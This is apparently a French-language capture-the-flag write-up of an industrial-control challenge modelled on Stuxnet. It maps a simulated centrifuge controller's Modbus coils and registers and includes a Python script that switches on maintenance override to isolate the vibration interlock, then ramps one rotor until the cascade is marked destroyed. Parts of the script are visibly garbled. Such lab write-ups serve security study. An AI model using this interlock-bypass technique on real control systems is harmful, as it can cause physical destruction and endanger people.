# Writeup — OT#007 · Centrifuge-Resonance

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5C43FA76BFC40EA0`
> Repository: Legeek117/battlectf2026_writeups
> Original path: writeups/ot/ot007-centrifuge-resonance.md
> Source: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/ot/ot007-centrifuge-resonance.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Un contrôleur de cascade de centrifugeuses pilote deux rotors (A « lourd/lent », B « léger/rapide ») avec un interlock de vibration censé forcer un arrêt contrôlé avant que la vibration n'atteigne le seuil destructif. Objectif, façon Stuxnet/Natanz : détruire physiquement la cascade en poussant la vibration au-delà du seuil destructif *via le chemin de contrôle légitime*, puis récupérer le flag qui consigne l'incident. Aucune source, aucune doc. Tout se découvre en scannant l'endpoint.

## Concept

Un contrôleur de cascade de centrifugeuses pilote deux rotors (A « lourd/lent », B « léger/rapide ») avec un interlock de vibration censé forcer un arrêt contrôlé avant que la vibration n'atteigne le seuil destructif. Objectif, façon Stuxnet/Natanz : détruire physiquement la cascade en poussant la vibration au-delà du seuil destructif *via le chemin de contrôle légitime*, puis récupérer le flag qui consigne l'incident. Aucune source, aucune doc. Tout se découvre en scannant l'endpoint.

## Objective

Reproduce the documented solution for Writeup — OT#007 · Centrifuge-Resonance and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 3. Modèle de contrôle
- 3. Modèle de contrôle (command 2)
- 4. La physique : la vibration vient du **différentiel
- 6. Exploitation

## Tools

python

## Phases

### analysis: 3. Modèle de contrôle

En actionnant coils et registres et en observant la télémétrie : input[0] est un champ de bits, pas un énuméré : Détails utiles : Les écritures FC6 dans les consignes persistent ; un pas de consigne trop grand (0 → 12000) lève un *fault* (status 3) → rampe progressive. Écrire une valeur hors plage dans HR12–23 lève aussi un fault.

Documented artifact:
coil0  = POWER (alimentation)            input[0] = STATUS (champ de bits)
coil1  = MAINTENANCE OVERRIDE            input[2] = vitesse rotor A
coil2  = enable rotor B                  input[3] = vitesse rotor B
HR10   = consigne vitesse rotor A        input[4] = VIBRATION
HR11   = consigne vitesse rotor B        flag     = input[20..56]  (1 char ASCII / registre)

### analysis: 3. Modèle de contrôle (command 2)

En actionnant coils et registres et en observant la télémétrie : input[0] est un champ de bits, pas un énuméré : Détails utiles : Les écritures FC6 dans les consignes persistent ; un pas de consigne trop grand (0 → 12000) lève un *fault* (status 3) → rampe progressive. Écrire une valeur hors plage dans HR12–23 lève aussi un fault.

Documented artifact:
bit0 (1) = running        bit1 (2) = interlock déclenché (arrêt contrôlé)
bit2 (4) = DÉTRUIT                        (3 = fault de consigne invalide)

### analysis: 4. La physique : la vibration vient du **différentiel**

Point clé découvert en corrélant les vitesses et la vibration : Preuves (deux rotors) : A1946/B3722→vib100, A3490/B6796→vib185, etc. ; et rotor B seul (A=0) → vibration maximale. Deux rotors synchronisés (différentiel ≈ 0) → vibration ≈ 0. C'est ce qui explique le rôle des « deux rotors » : la vibration destructrice naît de l'écart de vitesse, pas de la vitesse absolue. L'interlock se déclenche quand la vibration atteint ~300 (soit un différentiel ≈ 5700).

**Expected:** vibration ≈ 0.055 × |vitesse_A − vitesse_B|

### exploitation: 6. Exploitation

1. Une seule socket persistante. 2. coil0 = 1 (power), coil1 = 1 (maintenance override → interlock isolé), coil2 = 1 (enable rotor B). 3. Rampe progressive de HR11 (rotor B) en laissant HR10 (rotor A) à 0 → différentiel maximal → vibration croît. 4. À vib ≈ 300, status passe à 4 (DÉTRUIT). 5. Lire input[0..100] et décoder chaque registre comme un caractère ASCII → flag. Script autonome (socket brute, sans dépendance) : Sortie :

```python
#!/usr/bin/env python3
import socket, struct, time

HOST, PORT = "{target_ip}", 6005

class MB:
    def __init__(s):
        s.s = socket.create_connection((HOST, PORT), timeout=5)
        s.s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1); s.t = 0
    def _txn(s, pdu):
        s.t = (s.t + 1) & 0xFFFF
        s.s.sendall(struct.pack(">HHHB", s.t, 0, len(pdu)+1, 1) + pdu)
        h = s._recv(7); n = struct.unpack(">H", h[4:6])[0]
        return s._recv(n-1)
    def _recv(s, n):
        b = b""
        while len(b) BHH", 4, a, c)); raw = p[2:2+p[1]]
        return [struct.unpack(">H", raw[i:i+2])[0] for i in range(0, len(raw), 2)]
    def wc(s, a, v): s._txn(struct.pack(">BHH", 5, a, 0xFF00 if v else 0))
    def wr(s, a, v): s._txn(struct.pack(">BHH", 6, a, v & 0xFFFF))

m = MB()
m.wc(0, 1); m.wc(1, 1); m.wc(2, 1)        # power + maintenance override + enable B
time.sleep(0.4)
for sp in range(1500, 16001, 1500):       # rampe PROGRESSIVE de rotor B (A reste à 0)
    m.wr(11, sp)
    for _ in range(4):
        time.sleep(0.4); iv = m.ir(0, 100)
        if iv[0] & 4:                     # bit2 = DÉTRUIT
            flag = "".join(chr(v) for v in iv if 32 <= v < 127)
            i = flag.find("<REDACTED_FLAG>', i)+1]); exit()
    print(f"HR11={sp:5d} spB={iv[3]:5d} vib={iv[4]:3d} status={iv[0]}")
```

### exploitation: 6. Exploitation (command 2)

1. Une seule socket persistante. 2. coil0 = 1 (power), coil1 = 1 (maintenance override → interlock isolé), coil2 = 1 (enable rotor B). 3. Rampe progressive de HR11 (rotor B) en laissant HR10 (rotor A) à 0 → différentiel maximal → vibration croît. 4. À vib ≈ 300, status passe à 4 (DÉTRUIT). 5. Lire input[0..100] et décoder chaque registre comme un caractère ASCII → flag. Script autonome (socket brute, sans dépendance) : Sortie :

Documented artifact:
HR11= 6000 spB=5663 vib=294 status=1
CENTRIFUGE DÉTRUITE → <REDACTED_FLAG>

## Source

- Repository: `Legeek117/battlectf2026_writeups`
- Path: `writeups/ot/ot007-centrifuge-resonance.md`
- Commit: `22ceb19d52c85bcfcd4bdc0c2395ebe352178bad`
- URL: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/ot/ot007-centrifuge-resonance.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
